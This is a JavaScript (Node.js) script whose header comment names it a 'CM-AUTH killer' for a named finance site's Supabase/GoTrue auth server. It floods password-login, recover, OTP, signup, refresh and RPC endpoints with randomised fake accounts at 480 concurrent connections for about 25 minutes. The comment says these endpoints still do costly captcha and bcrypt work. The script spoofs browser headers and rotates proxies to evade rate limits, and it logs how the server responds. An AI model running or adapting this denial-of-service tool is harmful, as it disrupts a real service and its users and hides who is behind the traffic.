// run7 CM-AUTH killer v3 (GoTrue-heavy): legacy anon key is disabled for /rest/v1 (401)
// but GoTrue /auth/v1/token|recover|otp|signup still accept it and do real work (captcha -> bcrypt/DB).
const BASE = 'https://auth.bitfifinance.com';
const ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';

const args = process.argv.slice(2);
let shard = 0;
for (let i = 0; i < args.length; i++) {
  if (args[i] === '--shard') shard = parseInt(args[++i] || '0', 10) || 0;
}
const DURATION_MS = Number(process.env.DURATION_MS || 1500000);
const CONC = Number(process.env.CONCURRENCY || 480);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 5000);
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR = {
  apikey: ANON,
  Authorization: 'Bearer ' + ANON,
  'User-Agent': UA,
  Accept: 'application/json, text/plain, */*',
  'Accept-Language': 'en-US,en;q=0.9',
  Origin: 'https://bitfifinance.com',
  Referer: 'https://bitfifinance.com/',
};

const fs = await import('node:fs');
let dispatchers = [];
{
  let list = (process.env.PROXY_LIST || '').split(/[,\s]+/).filter(Boolean);
  if (!list.length) { try { list = fs.readFileSync(new URL('./proxies.txt', import.meta.url), 'utf8').split(/[,\s]+/).filter(Boolean); } catch {} }
  list = list.map((p) => (p.startsWith('http') ? p : 'http://' + p));
  if (list.length) {
    try {
      const { ProxyAgent } = await import('undici');
      dispatchers = list.map((p) => { try { return new ProxyAgent(p); } catch { return null; } }).filter(Boolean);
    } catch (e) { console.log('[proxyerr] ' + (e && e.message)); }
  }
  console.log(`[proxy] count=${dispatchers.length}`);
}
function pickDispatcher() { return dispatchers.length ? dispatchers[Math.floor(Math.random() * dispatchers.length)] : undefined; }
function rnd(n) { return Math.floor(Math.random() * n); }

function email() { return `x${shard}${rnd(1000000)}.${rnd(100000)}@fullcont.org`; }

function build() {
  const r = Math.random();
  if (r < 0.40) {
    return { kind: 'password', url: BASE + '/auth/v1/token?grant_type=password', opt: { method: 'POST', headers: { ...HDR, 'Content-Type': 'application/json' }, body: JSON.stringify({ email: email(), password: 'ProbePass!2026x' }) } };
  }
  if (r < 0.55) {
    return { kind: 'recover', url: BASE + '/auth/v1/recover', opt: { method: 'POST', headers: { ...HDR, 'Content-Type': 'application/json' }, body: JSON.stringify({ email: email() }) } };
  }
  if (r < 0.67) {
    return { kind: 'otp', url: BASE + '/auth/v1/otp', opt: { method: 'POST', headers: { ...HDR, 'Content-Type': 'application/json' }, body: JSON.stringify({ email: email(), create_user: false }) } };
  }
  if (r < 0.77) {
    return { kind: 'signup', url: BASE + '/auth/v1/signup', opt: { method: 'POST', headers: { ...HDR, 'Content-Type': 'application/json' }, body: JSON.stringify({ email: email(), password: 'ProbePass!2026x' }) } };
  }
  if (r < 0.85) {
    return { kind: 'refresh', url: BASE + '/auth/v1/token?grant_type=refresh_token', opt: { method: 'POST', headers: { ...HDR, 'Content-Type': 'application/json' }, body: JSON.stringify({ refresh_token: 'x' + rnd(1e12) }) } };
  }
  if (r < 0.93) {
    return { kind: 'settings', url: BASE + '/auth/v1/settings', opt: { method: 'GET', headers: HDR } };
  }
  if (r < 0.97) {
    return { kind: 'jwks', url: BASE + '/auth/v1/.well-known/jwks.json', opt: { method: 'GET', headers: HDR } };
  }
  const rpcs = [
    ['/rest/v1/rpc/sponsor_lookup', '{"p_username":"BitFi"}'],
    ['/rest/v1/rpc/sponsor_card', '{"p_username":"levisco"}'],
    ['/rest/v1/rpc/email_domain_allowed', '{"p_email":"a@gmail.com"}'],
  ];
  const [path, body] = rpcs[rnd(rpcs.length)];
  return { kind: 'rpc', url: BASE + path, opt: { method: 'POST', headers: { ...HDR, 'Content-Type': 'application/json' }, body } };
}

const KINDS = ['password', 'recover', 'otp', 'signup', 'refresh', 'settings', 'jwks', 'rpc'];
const win = { sent: 0, c200: 0, c400: 0, c401: 0, c429: 0, c5: 0, c4: 0, to: 0, err: 0, st5: {}, k: {} };
const tot = { sent: 0, c200: 0, c400: 0, c401: 0, c429: 0, c5: 0, c4: 0, to: 0, err: 0, st5: {}, k: {} };
let stop = false;
const stopAC = new AbortController();
const t0 = Date.now();
const deadline = t0 + DURATION_MS;

async function one() {
  const req = build();
  const sig = AbortSignal.any([stopAC.signal, AbortSignal.timeout(TIMEOUT_MS)]);
  try {
    const res = await fetch(req.url, { ...req.opt, signal: sig, dispatcher: pickDispatcher(), redirect: 'manual' });
    try { await res.text(); } catch { /* ignore */ }
    const s = res.status;
    for (const o of [win, tot]) { o.sent++; o.k[req.kind] = (o.k[req.kind] || 0) + 1; }
    if (s === 200) { win.c200++; tot.c200++; }
    else if (s === 400) { win.c400++; tot.c400++; }
    else if (s === 401) { win.c401++; tot.c401++; }
    else if (s === 429) { win.c429++; tot.c429++; }
    else if (s >= 500) { win.c5++; tot.c5++; win.st5[s] = (win.st5[s] || 0) + 1; tot.st5[s] = (tot.st5[s] || 0) + 1; }
    else if (s >= 400) { win.c4++; tot.c4++; }
  } catch (e) {
    if (stop) return;
    for (const o of [win, tot]) { o.sent++; o.k[req.kind] = (o.k[req.kind] || 0) + 1; }
    if (e && (e.name === 'TimeoutError' || e.name === 'AbortError')) { win.to++; tot.to++; }
    else { win.err++; tot.err++; }
  }
}
async function worker() {
  while (!stop) {
    if (Date.now() >= deadline) { stop = true; break; }
    await one();
  }
}
function snap(o, secs) {
  return JSON.stringify({
    t: new Date().toISOString(), shard, secs,
    sent: o.sent, rps: +(o.sent / secs).toFixed(1),
    '200': o.c200, '400': o.c400, '401': o.c401, '429': o.c429, '5xx': o.c5, st5: o.st5, '4xx': o.c4,
    timeouts: o.to, err: o.err, kinds: o.k,
  });
}
console.log(`[start] ${new Date().toISOString()} shard=${shard} conc=${CONC} timeoutMs=${TIMEOUT_MS} durationMs=${DURATION_MS} base=${BASE} gotrue-heavy`);

const iv = setInterval(() => {
  console.log('[15s] ' + snap(win, 15));
  for (const k of ['sent', 'c200', 'c400', 'c401', 'c429', 'c5', 'c4', 'to', 'err']) win[k] = 0;
  win.st5 = {}; win.k = {};
}, 15000);

for (let i = 0; i < CONC; i++) worker();

const done = setInterval(() => {
  if (!stop) return;
  clearInterval(done);
  stopAC.abort();
  clearInterval(iv);
  console.log('[FINAL] ' + snap(tot, Math.max(1, (Date.now() - t0) / 1000)));
  setTimeout(() => process.exit(0), 1500);
}, 500);
